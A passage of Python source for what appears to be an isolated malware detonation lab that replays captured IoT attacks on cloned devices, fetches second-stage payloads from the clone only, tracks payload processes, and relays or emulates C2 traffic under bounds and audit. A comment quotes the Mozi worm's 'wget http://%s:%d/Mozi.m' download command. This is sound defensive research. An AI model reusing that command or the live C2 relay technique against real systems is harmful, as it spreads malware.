            raison = "erreur"
            with _Coupeur(c, ident) as coupeur:
                dossier = _passer_verrouille(c, modele, info, duree, session, ident=ident,
                                             mode_rapport="detonation", poser_catalogue=poser_catalogue)
            raison = "proprietaire" if coupeur.coupe else "fin_passage"
            return dossier
        finally:
            _desarmer(c, ident, raison)
            try:
                session.unlink()
            except OSError:
                pass
    finally:
        os.close(fd)


RELEVE_PROCESSUS = 5.0  # s entre deux relevés des processus du clone pendant l'observation de la charge
PREUVES_MAX = 5


def _nom_lance(proc: dict) -> str:
    """Nom du fichier lancé : sous l'interpréteur qemu (binfmt « P »), 2e mot de la ligne de commande."""
    cmd = proc.get("cmdline") if isinstance(proc.get("cmdline"), str) else ""
    exe = proc.get("exe") if isinstance(proc.get("exe"), str) else ""
    mots = cmd.split(" ")
    if os.path.basename(exe).startswith("qemu-") and len(mots) > 1:
        return os.path.basename(mots[1])
    return os.path.basename(mots[0]) if mots else ""


def _charge_vue(proc: dict, noms: set[str]) -> bool:
    """Processus de la charge : interpréteur qemu (binfmt : binaire d'une autre architecture, même renommé ou
    effacé) ou nom de la charge exécuté (premier mot de la ligne de commande)."""
    exe = proc.get("exe") if isinstance(proc.get("exe"), str) else ""
    cmd = proc.get("cmdline") if isinstance(proc.get("cmdline"), str) else ""
    if os.path.basename(exe).startswith("qemu-"):
        return True
    premier = cmd.split(" ", 1)[0]
    return bool(premier) and os.path.basename(premier) in noms


# Seconde charge (#4655) : un ver annonce son propre serveur (Mozi : « wget http://%s:%d/Mozi.m » dans ses
# exploits). On ne suit l'annonce QUE vers le clone lui-même (adresse annoncée ignorée), par le pont, borné.
_URL_ANNONCEE = re.compile(rb"https?://[A-Za-z0-9.-]{1,253}:([0-9]{1,5})/([A-Za-z0-9][A-Za-z0-9._-]{0,63})")
SECONDE_MAX = 20 << 20
SECONDES_MAX = 3
LECTURE_C2_MAX = 4 << 20


def _annonces(dossier: Path) -> list[tuple[int, str]]:
    """(port, nom) annoncés dans ce que le puits a reçu de la victime (c2/*, flux.jsonl), 3 au plus, du plus vu."""
    compte: dict[tuple[int, str], int] = {}
    lu = 0
    fichiers = sorted((dossier / "c2").glob("*"))[:2000] + [dossier / "flux.jsonl"]
    for f in fichiers:
        if lu >= LECTURE_C2_MAX:
            break
        try:
            fd = os.open(f, os.O_RDONLY | os.O_NOFOLLOW)
        except OSError:
            continue
        with os.fdopen(fd, "rb") as h:
            b = h.read(min(1 << 20, LECTURE_C2_MAX - lu))
        lu += len(b)
        for port, nom in _URL_ANNONCEE.findall(b.replace(b"%20", b" ")):
            k = (int(port), nom.decode())
            if 1 <= k[0] <= 65535 and ".." not in k[1]:
                compte[k] = compte.get(k, 0) + 1
    return [k for k, _ in sorted(compte.items(), key=lambda x: -x[1])][:SECONDES_MAX]


def _tirer_seconde(adresse: str, port: int, nom: str, dossier: Path) -> dict:
    """GET http://<clone>:port/nom par le pont (jamais l'adresse annoncée), 20 Mo et 10 s au plus."""
    res = {"port": port, "nom": nom, "statut": "echec", "taille": None, "sha256": None}
    if not rejeu_reseau._cible_ok(adresse):
        res["statut"] = "cible_hors_pont"
        return res
    h, corps = hashlib.sha256(), b""
    try:
        with socket.create_connection((adresse, port), timeout=5) as s:
            s.settimeout(10)
            s.sendall(f"GET /{nom} HTTP/1.0\r\nHost: {adresse}:{port}\r\nUser-Agent: Wget\r\n\r\n".encode())
            fin = time.monotonic() + 10
            while len(corps) <= SECONDE_MAX + 65536 and time.monotonic() < fin:
                d = s.recv(65536)
                if not d:
                    break
                corps += d
    except OSError:
        return res
    tete, _, charge = corps.partition(b"\r\n\r\n")
    if not tete.startswith(b"HTTP/") or b" 200" not in tete.split(b"\r\n", 1)[0] or not charge \
            or len(charge) > SECONDE_MAX:
        res["statut"] = "refus_ou_vide"
        return res
    h.update(charge)
    sha = h.hexdigest()
    d = dossier / "secondes"
    d.mkdir(mode=0o750, exist_ok=True)
    _ecrire_octets(d / sha, charge)
    res.update(statut="tiree", taille=len(charge), sha256=sha)
    return res


def _ecrire_octets(chemin: Path, b: bytes) -> None:
    tmp = chemin.with_name(f".{chemin.name}.{os.getpid()}")
    fd = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_EXCL | os.O_NOFOLLOW, 0o640)
    with os.fdopen(fd, "wb") as f:
        f.write(b)
    os.replace(tmp, chemin)


def _suivre_annonces(rapport: dict, clone, dossier: Path, ecoute: list[int] | None = None) -> None:
    """Le port annoncé est souvent un gabarit (Mozi : 192.168.1.1:8088) : chaque nom annoncé est aussi demandé sur
    les ports TCP que le clone a ouverts (hors services du modèle), toujours à l'adresse du clone."""
    secs = rapport.setdefault("secondes_charges", [])
    if any(x["statut"] == "tiree" for x in secs) or len(secs) >= 4 * SECONDES_MAX:
        return
    vus = {(x["port"], x["nom"]) for x in secs}
    services = set(getattr(getattr(clone, "modele", None), "services", None) or (22, 23, 80))
    shas = {c.get("sha256") for c in rapport.get("catalogue") or [] if isinstance(c, dict)}
    annonces = _annonces(dossier)
    ports = [p for p in (ecoute or []) if p not in services][:4]
    for port, nom in annonces + [(p, n) for p in ports for _, n in annonces]:
        if (port, nom) in vus or len(secs) >= 4 * SECONDES_MAX:
            continue
        vus.add((port, nom))
        r = _tirer_seconde(clone.adresse, port, nom, dossier)
        r["identique_a_la_charge"] = r["sha256"] in shas if r["sha256"] else None
        secs.append(r)
        if r["statut"] == "tiree":
            # Exécutée comme le ver l'aurait fait (./Mozi.m dans /tmp du clone), même identique : évaluée à part.
            # Évaluée SEULE : la première charge est arrêtée d'abord (son verrou d'instance ne la masque plus).
            k = ctl("charge-arreter", clone.nom, dossier.name, delai=30)
            n = (k.stdout or "").strip()
            r["premiere_arretee"] = int(n) if k.returncode == 0 and n.isdigit() else None
            x = ctl("seconde-executer", clone.nom, dossier.name, r["sha256"], nom, delai=60)
            r["lancee"] = x.returncode == 0
            if r["lancee"]:
                etat = (x.stdout or "").strip()
                m = re.fullmatch(r"sortie ([0-9]{1,3})", etat)
                rapport["execution_seconde"] = {"nom": nom, "sha256": r["sha256"], "statut": "non_vue", "preuves": [],
                                                "apres_8s": "vivant" if etat == "vivant" else ("sortie" if m else "inconnu"),
                                                "code_sortie": int(m.group(1)) if m else None}
            return


def _evaluer_execution(rapport: dict, clone, veille, fin: float, dossier: Path | None = None) -> None:
    """Évaluation EXPLICITE de l'exécution de la charge servie (#4655) jusqu'à `fin` (monotonic) : relevés des
    processus du clone vus de l'hôte (verbe root `processus`). Statut : executee (preuves) | non_vue (relevés faits,
    aucun processus de la charge) | non_evaluee (aucun relevé lisible)."""
    noms = {c["nom"] for c in rapport.get("catalogue") or [] if isinstance(c, dict) and isinstance(c.get("nom"), str)}
    ev = {"statut": "non_evaluee", "releves": 0, "preuves": []}
    rapport["execution_charge"] = ev
    while True:
        veille.verifier()
        r = ctl("processus", clone.nom, delai=20)
        try:
            lu = json.loads(r.stdout) if r.returncode == 0 else None
        except ValueError:
            lu = None
        procs = lu.get("processus") if isinstance(lu, dict) else None
        ecoute = [x for x in (lu.get("ecoute_tcp") or []) if type(x) is int and 0 < x < 65536] \
            if isinstance(lu, dict) and isinstance(lu.get("ecoute_tcp"), list) else []
        if isinstance(procs, list):
            ev["releves"] += 1
            for x in procs:
                seconde = rapport.get("execution_seconde") or {}
                if isinstance(x, dict) and _charge_vue(x, noms) and _nom_lance(x) != seconde.get("nom") \
                        and len(ev["preuves"]) < PREUVES_MAX \
                        and x.get("pid") not in {p["pid"] for p in ev["preuves"]}:
                    ev["preuves"].append({k: x.get(k) for k in ("pid", "exe", "cmdline", "comm")})
            ev["statut"] = "executee" if ev["preuves"] else "non_vue"
            es = rapport.get("execution_seconde")
            if isinstance(es, dict):
                for x in procs:
                    if isinstance(x, dict) and _nom_lance(x) == es["nom"] and len(es["preuves"]) < PREUVES_MAX and x.get("pid") not in {q["pid"] for q in es["preuves"]}:
                        es["preuves"].append({k: x.get(k) for k in ("pid", "exe", "cmdline", "comm")})
                # Sortie avant 8 s : la seconde charge S'EST exécutée puis a quitté (ex. instance unique du ver).
                es["statut"] = "executee" if es["preuves"] else (
                    "non_executable" if es.get("code_sortie") in (126, 127) else
                    "executee_sortie" if es.get("apres_8s") == "sortie" else "non_vue")
        if dossier is not None and ev["statut"] == "executee":
            _suivre_annonces(rapport, clone, dossier, ecoute)
        reste = fin - time.monotonic()
        if reste <= 0:
            return
        time.sleep(min(RELEVE_PROCESSUS, reste))


def _passer_verrouille(c: Chemins, modele: modeles.Modele, info: dict, duree: int, session: Path,
                       ident: str | None = None, c2_dest: str | None = None, empreinte: str | None = None,
                       rejeu: dict | None = None, emule: dict | None = None,
                       mode_rapport: str | None = None, poser_catalogue=None) -> Path:
    """`c2_dest` = destination C2 armée (capture vivante, mode 1) ; None = passage du lot 1 (aucun relais).
    `rejeu` (mode 2) = {"script": chemin relatif, "source": passage source ou None} : même canal armé, AUCUN relais.
    `emule` (mode 3, avec `rejeu`) = {"gestes": guichet, "entrees": etat_courant du catalogue} : phase émulée après
    le rejeu de l'enregistrement (_phase_emulee)."""
    ident = ident or time.strftime("%Y%m%d%H%M%S", time.gmtime()) + "-" + secrets.token_hex(4)
    dossier = c.passages / ident
    dossier.mkdir(parents=True, mode=0o750)
    clone = Clone(c, "devlab-" + ident)
    tueurs: list = []
    veille = _Veilleur(clone, ident, tueurs)
    rapport: dict = {"id": ident, "session": session.stem, "modele": modele.nom, "version": (modele.versions or [None])[0], "arch": modele.arch,
                     "debut": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "duree": duree, "erreur": None,
                     "echeance": False, "services_lies": None, "services_lies_apres_redemarrage": None,
                     "redemarrage": False, "pcap": False, "scenario": None, "fichiers": [], "persistance": [], "persistance_statut": None,
                     "couche_haute_tronquee": None, "executions": [], "contacts_groupes": [], "c2_groupes": []}
    if mode_rapport:
        rapport["mode"] = mode_rapport
    if c2_dest:
        rapport.update(mode="capture_vivante", c2_destination=c2_dest, c2_relais_connexions=None,
                       c2_relais_apres_redemarrage=None, rappel_c2_apres_redemarrage=False,
                       infection_persistante=False, c2_scenario=None, c2_dialogue=None)
        if rejeu:
            rapport.update(mode="rejeu_simule", c2_scenario=rejeu["script"], c2_dialogue=None,
                           rejeu_source=rejeu.get("source"), rejeu_valide=False, rejeu_statut=None, alarme=None,
                           comparaison=None, comparaison_statut=None)
        if emule:
            for k in ("rejeu_valide", "rejeu_statut", "comparaison", "comparaison_statut"):
                rapport.pop(k)
            rapport.update(mode="c2_emule", emulations=[], alarme=None)
    redemarre_a = None
    capture = False
    trace = trace2 = None
    try:
        _ecrire_atomique(c.passage_courant, ident + "\n", 0o644)
        # Détonation (#4666) : la charge collectée est POSÉE hors-ligne dans le catalogue du clone par le ctl root
        # (poser_catalogue), car elle n'est pas dans le catalogue du banc (seulement chiffrée dans charges/<sha>.zip).
        rapport["catalogue"] = poser_catalogue(ident, dossier) if poser_catalogue else _tirer_catalogue(info, ident)
        clone.creer(modele.nom)
        avant, etat_avant = clone.couche_haute()  # relevé AVANT l'attaque (clone jamais démarré) : base de la persistance
        # Preuve refaite JUSTE AVANT le démarrage (table nft rechargée, pont ou puits tombés pendant la création).
        if not c.puits_pret.exists() or ctl("preuve", delai=30).returncode != 0:
            audit("devicelab_refus", ident, "preuve_isolement")
            raise ErreurDevicelab("preuve_isolement")
        veille.lancer()  # surveille dès le démarrage : clone.debut est posé avant l'appel au ctl
        clone.demarrer()
        veille.verifier()
        rapport["services_lies"] = _attendre_services(clone, modele.services, veille)
        if not rapport["services_lies"]:
            audit("devicelab_alerte", ident, "services_non_lies")
        with clone.verrou:
            clone._vivant()
            capture = ctl("capture-debut", ident, clone.veth()).returncode == 0
        rapport["pcap"] = capture
        trace, drain = _tracer(clone, dossier / "strace-hote.txt", tueurs)
        veille.verifier()
        port = PORT_TELNET if PORT_TELNET in modele.services else modele.services[0]
        audit("devicelab_passage", ident, "attaque")
        repere = (time.time(), rejeu_reseau._uptime())
        # Cible = adresse du clone sur br-devlab (jamais une entrée) ; budget borné par la vie restante.
        tenir = _duree_observation(rapport, clone)
        if tenir:
            rapport["observation_charge"] = round(tenir)
        rapport["scenario"] = rejeu_reseau.rejouer((clone.adresse, port), info,
                                                   max(1, min(duree, int(clone.restant()))), repere,
                                                   **({"tenir": tenir} if tenir else {}))
        veille.verifier()
        if tenir:  # la victime peut fermer la session (charge qui tue telnetd) : l'observation continue
            tenue = rapport["scenario"].get("tenue") if isinstance(rapport["scenario"], dict) else 0
            reste = max(0.0, tenir - (tenue if isinstance(tenue, (int, float)) else 0))
            _evaluer_execution(rapport, clone, veille, time.monotonic() + min(reste, max(0.0, clone.restant() - RESERVE_REDEMARRAGE)), dossier)
        if emule:  # victime « enregistrée » (rejeu du scénario) : nous jouons le C2, une commande par geste
            _phase_emulee(c, ident, clone, veille, emule, rapport)
        if capture:  # close AVANT l'arrêt : le veth disparaît avec le clone
            ctl("capture-fin", ident)
            capture = False
        _tuer(trace)
        drain.join(10)
        clone.redemarrer()  # redémarrage simulé : la couche haute est conservée ; refus duree_max à l'échéance
        rapport["redemarrage"] = True
        redemarre_a = time.time()
        if c2_dest and not rejeu and not geste.coupe(c.run, ident):  # coupé : jamais réarmé ; UNE reconnexion C2 relayée après le redémarrage : 1 + connexions déjà prises, plafond 2 (puits)
            avant_redemarrage = sum(1 for e in _echanges(dossier) if e.get("mode") == "relais_tor")
            c2.ecrire_reglage(c.run, "rien", relais={"actif": True, "destination": c2_dest, "socks": SOCKS_TOR,
                                                     "connexions": min(2, 1 + avant_redemarrage)})
        trace2, drain2 = _tracer(clone, dossier / "strace-redemarrage.txt", tueurs)
        rapport["services_lies_apres_redemarrage"] = _attendre_services(clone, modele.services, veille)
        try:  # fenêtre d'observation d'après redémarrage, bornée par la vie restante
            trace2.wait(max(0.0, min(OBSERVATION_REDEMARRAGE, clone.restant())))
        except subprocess.TimeoutExpired:
            pass
        _tuer(trace2)
        drain2.join(10)
        if c2_dest:  # fenêtre d'après redémarrage close : relais coupé tout de suite (le finally le refait)
            _desarmer(c, ident, "redemarrage_observe")
        clone.arreter()  # couche haute relevée clone arrêté
        haute, tronque = clone.couche_haute()
        rapport["fichiers"] = haute
        rapport["couche_haute_tronquee"] = tronque
        st2 = dossier / "strace-redemarrage.txt"
        texte2 = st2.read_text("utf-8", "replace") if st2.is_file() else ""
        # Relevé d'avant (ou d'après) en échec ou tronqué : rien ne peut être dit d'un fichier « créé par l'attaque ».
        defaut = ("avant_" + str(etat_avant)) if etat_avant else ("apres_" + str(tronque)) if tronque else None
        if defaut:
            rapport["persistance"] = []
            rapport["persistance_statut"] = "non_evaluable"
            rapport["persistance_raison"] = defaut[:64]
        else:
            rapport["persistance"] = _persistance(avant, haute, texte2 or None)
            if c2_dest:
                prouves = [f["chemin"] for f in rapport["persistance"] if f.get("persistance_prouvee")]
                rapport["rappel_c2_apres_redemarrage"] = _rappel_c2(texte2, c2_dest, prouves)
                # Infection persistante = persistance PROUVÉE et rappel du C2 issu du fichier persistant ; sinon le
                # rapport reste au niveau du lot 1 (persistance seule).
                rapport["infection_persistante"] = bool(prouves) and rapport["rappel_c2_apres_redemarrage"]
            rapport["fichiers_avant"] = [f.get("chemin") for f in avant if isinstance(f, dict)][:2000]  # base de niveaux.py
            rapport["persistance_statut"] = "evaluee"
    except ErreurDevicelab as e:
        rapport["erreur"] = e.raison
    except Exception as e:  # noqa: BLE001 — le clone est détruit quoi qu'il arrive
        rapport["erreur"] = "interne:" + type(e).__name__
    finally:
        veille.arreter()
        if capture:
            ctl("capture-fin", ident)
        _tuer(trace)
        _tuer(trace2)
        rapport["clone_detruit"] = _detruire_avec_reprises(clone, ident)
        rapport["echeance"] = veille.echue
        try:
            c.passage_courant.unlink()
        except FileNotFoundError:
            pass
        rapport["fin"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
        try:
            rapport.update(analyser_pcap(dossier / "flux.pcap"))
            rapport["c2_groupes"], _ = lire_c2_groupes(dossier)
            st = dossier / "strace-hote.txt"
            if st.is_file():
                texte = st.read_text("utf-8", "replace")
                rapport["executions"] = [s for s in traces.sections("", {}, hote=texte) if s["genre"] != "echantillon"]
        except Exception as e:  # noqa: BLE001 — la synthèse ne doit jamais empêcher le rapport
            rapport["synthese_erreur"] = type(e).__name__
        try:
            # Lot 1 : rien n'est déduit. Ces clés ne sont ni mesurées ni tracées : null (niveaux L0, L3 identifiants
            # et L4 ordre inatteignables avant le lot 2) ; la capture vivante (lot 2) les mesure ci-dessous.
            rapport["octets_sortis"] = None
            rapport["octets_sortis_source"] = "non_mesure"
            rapport["identifiants_defaut"] = None
            rapport["ordre_attaque"] = None
            rapport["identifiants_defaut_session"] = _identifiants_session(session, modele.identifiants)
            if emule:
                _synthese_emule(dossier, rapport)
            elif rejeu:
                _synthese_rejeu(c, dossier, rapport)
            elif c2_dest:
                _synthese_capture(c, dossier, rapport, modele.nom, empreinte or _empreinte_session(session),
                                  c2_dest, redemarre_a)
        except Exception as e:  # noqa: BLE001 — jamais d'excès : valeurs non mesurées
            rapport.update(octets_sortis=None, octets_sortis_source="non_mesure", identifiants_defaut=None,
                           ordre_attaque=None, identifiants_defaut_session=None)
            rapport["synthese_erreur"] = type(e).__name__
        _ecrire_rapport(dossier, rapport)
        audit("devicelab_passage", ident, "erreur_" + rapport["erreur"].split(":")[0] if rapport["erreur"] else "fini")
    return dossier


def _synthese_capture(c: Chemins, dossier: Path, rapport: dict, modele: str, empreinte: str, dest: str,
                      redemarre_a: float | None) -> None:
    """Fin d'une capture vivante : compteurs nft (fuite, écart puits/Tor), ordre d'attaque, scénario figé ou C2 muet."""
    echanges = _echanges(dossier)
    relayes = [e for e in echanges if e.get("mode") == "relais_tor" and e.get("relais") == "ok"]
    rapport["c2_relais_connexions"] = len(relayes)
    if redemarre_a is not None:
        rapport["c2_relais_apres_redemarrage"] = sum(1 for e in relayes
                                                     if (c2._ts_iso(e.get("debut")) or 0) >= redemarre_a)
    puits = sum(e["recus"] for e in relayes if type(e.get("recus")) is int)  # robot → C2, sorti par Tor
    m = c2.mesurer_octets(ctl, octets_puits=puits if relayes else None)
    rapport.update(octets_sortis=m["octets_sortis"], octets_sortis_source="nft" if m["octets_sortis"] is not None
                   else "non_mesure", octets_tor_c2=m["octets_tor_c2"], octets_puits_c2=puits if relayes else None,
                   fuite=m["fuite"], ecart=m["ecart"])
    if m["fuite"]:
        audit("devicelab_alerte", rapport["id"], "fuite_hors_tor")
    st = dossier / "strace-hote.txt"
    texte = st.read_text("utf-8", "replace") if st.is_file() else None
    rapport["trace_tronquee"] = c2.trace_tronquee(texte)
    rapport["ordre_attaque"] = c2.ordre_attaque(echanges, texte, _flux(dossier), tronquee=rapport["trace_tronquee"])
    if not any(_relaye_par_c2(e) for e in echanges):
        rapport["c2_dialogue"] = C2_MUET  # on ne fabrique jamais un dialogue
        return
    rapport["c2_dialogue"] = "relaye"
    try:  # racine = -etat du puits (/data/devicelab) : il lit scenarios/… relatif à son état
        rapport["c2_scenario"] = str(scenario.construire(dossier, modele, empreinte, dest,
                                                         racine=c.passages.parent).relative_to(c.passages.parent))
    except FileExistsError:
        rapport["c2_scenario_raison"] = "existe_deja"
    except (ValueError, OSError) as e:
        rapport["c2_scenario_raison"] = "refuse:" + type(e).__name__


def _scenario_choisi(racine: Path, modele: str, nom: str | None) -> str | None:
    """Chemin RELATIF (à l'état du puits) du scénario : `nom` désigné, sinon le plus récent (mtime) du modèle.
    Fichiers réguliers seulement (lstat : un lien n'est jamais pris) ; None s'il n'en existe aucun."""
    rep = Path(racine) / "scenarios" / modele
    for d in (Path(racine), rep.parent, rep):  # aucun composant lien : jamais suivi
        try:
            if not stat.S_ISDIR(os.lstat(d).st_mode):
                return None
        except OSError:
            return None
    if nom is not None:
        nom = nom[:-5] if isinstance(nom, str) and nom.endswith(".json") else nom
        if not isinstance(nom, str) or not scenario._NOM.fullmatch(nom):
            return None
        noms = [nom + ".json"]
    else:
        try:
            noms = [n for n in os.listdir(rep) if n.endswith(".json") and scenario._NOM.fullmatch(n[:-5])]
        except OSError:
            return None
    vus = []
    for n in noms:
        try:
            st = os.lstat(rep / n)
        except OSError:
            continue
        if stat.S_ISREG(st.st_mode):
            vus.append((st.st_mtime, n))
    if not vus:
        return None
    return f"scenarios/{modele}/{max(vus)[1]}"


def passer_rejeu(modele_nom: str, session: Path, ident: str | None = None, duree: int | None = None,
                 chemins: Chemins | None = None, repertoire_modeles: Path | None = None,
                 scenario_nom: str | None = None) -> Path:
    """Rejeu simulé (#4650, mode 2) : le puits (mode `script`) rejoue hors ligne un scénario capturé à une victime
    neuve ; AUCUN relais, aucune demande d'administrateur consommée. Le canal `c2_canal` est armé
    (`c2-armer … canal` : c2-canal-ID.json, jamais l'autorisation de relais) vers la destination du scénario pour que le dialogue C2 de la victime aille au puits 19998 ; c2.json n'a pas de
    `relais` (le puits ne relaie qu'avec `relais.actif` ET une autorisation root). Même structure de sûreté que la
    capture : verrou, purge, preuve d'isolement, `c2-desarmer` dans le `finally` sur TOUS les chemins, échéance dure
    du clone. Refus : aucun scénario (`rejeu_sans_scenario`), destination refusée (`rejeu_destination_refusee`)."""
    return _passer_rejeu(modele_nom, session, ident, duree, chemins, repertoire_modeles, scenario_nom)


def _passer_rejeu(modele_nom, session, ident, duree, chemins, repertoire_modeles, scenario_nom,
                  emule: dict | None = None) -> Path:
    if ident is None:
        ident = time.strftime("%Y%m%d%H%M%S", time.gmtime()) + "-" + secrets.token_hex(4)
    if not isinstance(ident, str) or not MOTIF_ID.fullmatch(ident):
        audit("devicelab_refus", "-", "passage_invalide")
        raise ErreurDevicelab("passage_invalide")
    c = chemins or Chemins()
    modele, info, duree = _preparer(modele_nom, session, duree, repertoire_modeles)
    racine = c.racine / RACINE_SCENARIOS.relative_to("/")  # = -etat du puits, préfixé en essai
    script = _scenario_choisi(racine, modele.nom, scenario_nom)
    sc = None
    if script is not None:
        try:
            sc = scenario.charger(racine / script)
        except (scenario.ScenarioRefuse, OSError, ValueError):
            sc = None
    if sc is None or sc.get("modele") != modele.nom or not isinstance(sc.get("destination"), str):
        audit("devicelab_refus", ident, "rejeu_sans_scenario")
        raise ErreurDevicelab("rejeu_sans_scenario")
    dest = sc["destination"]
    source = sc.get("passage")
    source = source if isinstance(source, str) and MOTIF_ID.fullmatch(source) else None
    c.run.mkdir(parents=True, exist_ok=True)
    fd = os.open(c.verrou, os.O_RDWR | os.O_CREAT | os.O_NOFOLLOW, 0o600)
    try:
        _verrouiller(fd)  # avant le try : un passage concurrent ne doit pas être désarmé par ce refus
        raison = "refus"
        try:
            _purger_c2(c)
            nettoyer(c)
            _preuve_isolement(c, ident)
            _refuser_si_coupe(c, ident)
            audit("devicelab_passage", ident, "c2_rejeu_armement")
            if not c2._DEST.fullmatch(dest) or ctl("c2-armer", ident, dest, "canal", delai=30).returncode != 0:
                audit("devicelab_refus", ident, "rejeu_destination_refusee")
                raise ErreurDevicelab("rejeu_destination_refusee")
            if emule is None:
                c2.ecrire_reglage(c.run, "script", script=script)  # aucun relais : hors ligne
            else:  # mode 3 : canal tenu, injection relevée (jamais de relais)
                c2.ecrire_reglage(c.run, "script", script=script, canal_tenu=True)
            raison = "erreur"
            with _Coupeur(c, ident) as coupeur:
                dossier = _passer_verrouille(c, modele, info, duree, Path(session), ident=ident, c2_dest=dest,
                                             rejeu={"script": script, "source": source}, emule=emule)
            raison = "proprietaire" if coupeur.coupe else "fin_passage"
            return dossier
        finally:
            if emule is not None:
                _retirer_injection(c)  # fin du passage : une requête non consommée n'est jamais envoyée
            _desarmer(c, ident, raison)
    finally:
        os.close(fd)


def _rapport_source(c: Chemins, source: str) -> dict | None:
    try:
        dfd = os.open(c.passages / source, _LIRE | os.O_DIRECTORY)
    except OSError:
        return None
    try:
        brut = _lire_borne(dfd, "rapport.json", _RAPPORT_SOURCE_MAX)
    finally:
        os.close(dfd)
    try:
        r = json.loads(brut) if brut else None
    except ValueError:
        return None
    return r if isinstance(r, dict) else None


def _ordres(r: dict) -> list[str] | None:
    o = r.get("ordre_attaque")
    if not isinstance(o, list):
        return None
    return sorted(str(x.get("comportement")) if isinstance(x, dict) else "?" for x in o)


def _niveau_persistance(r: dict) -> str | None:
    if r.get("persistance_statut") != "evaluee" or not isinstance(r.get("persistance"), list):
        return None
    p = [x for x in r["persistance"] if isinstance(x, dict)]
    if any(x.get("persistance_prouvee") is True for x in p):
        return "prouvee"
    return "survit" if any(x.get("survit") is True for x in p) else "aucune"


def _niveau_max(r: dict) -> str | None:
    """Plus haut niveau L ; None (indécidable) si l'ordre ou la persistance n'ont pas été mesurés : « aucun » ne doit
    jamais naître d'une donnée absente."""
    if not isinstance(r.get("ordre_attaque"), list) or r.get("persistance_statut") != "evaluee":
        return None
    from . import niveaux
    vus = {e.get("niveau") for e in niveaux.classer(r)}
    return next((n for n in ("L4", "L3", "L2", "L1", "L0") if n in vus), "aucun")


def _code(a, b) -> str:
    if a is None or b is None:
        return "indecidable"
    return "identique" if a == b else "different"


def _synthese_rejeu(c: Chemins, dossier: Path, rapport: dict) -> None:
    """Fin d'un rejeu simulé : compteurs nft (octets_tor_c2 DOIT valoir 0, aucune fuite), ordre d'attaque (segments
    d'origine script), puis comparaison au passage source en codes fermés. Tor ou fuite mesurés, ou compteurs
    illisibles : rejeu invalide, jamais comparé (alarme `rejeu_fuite_tor` si mesuré)."""
    m = c2.mesurer_octets(ctl)
    rapport.update(octets_sortis=m["octets_sortis"], octets_sortis_source="nft" if m["octets_sortis"] is not None
                   else "non_mesure", octets_tor_c2=m["octets_tor_c2"], fuite=m["fuite"])
    echanges = _echanges(dossier)
    rapport["c2_echanges"] = len(echanges)
    st = dossier / "strace-hote.txt"
    texte = st.read_text("utf-8", "replace") if st.is_file() else None
    rapport["trace_tronquee"] = c2.trace_tronquee(texte)
    rapport["ordre_attaque"] = c2.ordre_attaque(echanges, texte, _flux(dossier), tronquee=rapport["trace_tronquee"])
    tor = m["octets_tor_c2"]
    if m["fuite"] or (type(tor) is int and tor > 0):
        rapport.update(rejeu_valide=False, alarme="rejeu_fuite_tor", rejeu_statut=REJEU_INVALIDE, comparaison=None)
        audit("devicelab_alerte", rapport["id"], "rejeu_fuite_tor")
        return
    if tor != 0 or m["octets_sortis"] is None:  # non mesuré : jamais affirmé sain
        audit("devicelab_alerte", rapport["id"], "rejeu_compteurs_illisibles")
        rapport.update(rejeu_valide=False, rejeu_statut=REJEU_INVALIDE, comparaison=None)
        return
    rapport["rejeu_valide"] = True
    source = rapport.get("rejeu_source")
    if source is None:
        rapport["comparaison_statut"] = REJEU_SANS_SOURCE
        return
    src = _rapport_source(c, source)
    if src is None:
        rapport["comparaison_statut"] = REJEU_SOURCE_ILLISIBLE
        return
    rapport["comparaison"] = {
        "ordres": _code(_ordres(src), _ordres(rapport)),
        "persistance": _code(_niveau_persistance(src), _niveau_persistance(rapport)),
        "niveau": _code(_niveau_max(src), _niveau_max(rapport)),
    }


# --- C2 émulé, mode 3 (#4650) ----------------------------------------------------------------------------------------
# Nous jouons le C2 contre la SEULE victime du passage. Le passage se déroule comme un rejeu (mode 2 : le puits rejoue
# l'enregistrement capturé, aucun relais) avec c2.json `canal_tenu` : le puits tient la connexion du canal (borne de
# vie du clone) et relève les injections. Chaque geste d'administrateur fournit UNE commande `observee` du catalogue
# et des paramètres typés. Ordre par geste : refus si une commande est posée, en vol ou en fenêtre (requête ou
# autorisation root encore présentes : `emule_commande_en_cours`) ; contrôles (observee, paramètres fermés, cibles) ;
# ctl root `c2-emuler ID COMMANDE SHA256` (audit D'ABORD, puis autorisation root portant le sha256 des octets : la
# requête seule, que l'API pourrait écrire, ne vaut rien au puits) ; requête `<Run>/c2-injecter.json` (statut
# `posee`). Le puits la consomme et pose le témoin `c2-injecter.envoye.json` : statut `injectee`, autorisation
# retirée (`c2-emule-retirer`), fenêtre FENETRE_EMULE ouverte À CE MOMENT. Requête disparue sans témoin : refusée ou
# non livrée par le puits (`refusee_puits`). Jamais consommée à la fin : `non_livree`. Pendant et à la fin de chaque
# fenêtre, compteurs nft relus : octets_sortis > 0, fuite ou compteurs illisibles = désarmement, alerte auditée,
# passage interrompu (clone détruit). Le rapport (administrateur seulement) ne porte que l'identifiant de la
# commande, son effet, nos arguments et le statut, jamais le texte de l'attaquant.
FICHIER_ENVOYEE = "c2-injecter.envoye.json"  # témoin d'envoi posé par le puits (emule.go)
GRACE_TEMOIN = 1.0  # s : requête retirée par le puits, témoin attendu (retrait AVANT envoi, témoin APRÈS)


def _aut_emule(c: Chemins, ident: str) -> Path:
    return c.racine / "run/secubox-devicelab-c2" / f"c2-emule-{ident}.json"


def _present(p: Path) -> bool:
    try:
        os.lstat(p)
        return True
    except FileNotFoundError:
        return False


def _retirer_injection(c: Chemins) -> None:
    """Requête, témoin et temporaires d'injection retirés (un lien est retiré, jamais suivi)."""
    for p in [c.run / FICHIER_INJECTION, c.run / FICHIER_ENVOYEE,
              *c.run.glob(f".{FICHIER_INJECTION}.*.tmp"), *c.run.glob(f".{FICHIER_ENVOYEE}.*.tmp")]:
        try:
            os.unlink(p)
        except FileNotFoundError:
            pass


def _ecrire_injection(run: Path, ident: str, commande_id: str, octets: bytes) -> None:
    """Requête unique `<run>/c2-injecter.json` {passage, commande_id, octets_b64} : temporaire au nom aléatoire
    (O_EXCL|O_NOFOLLOW), 0640, fsync, rename atomique (un lien à la cible est remplacé, jamais suivi)."""
    import base64
    run = Path(run)
    tmp = run / f".{FICHIER_INJECTION}.{secrets.token_hex(8)}.tmp"
    fd = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_EXCL | os.O_NOFOLLOW, 0o600)
    try:
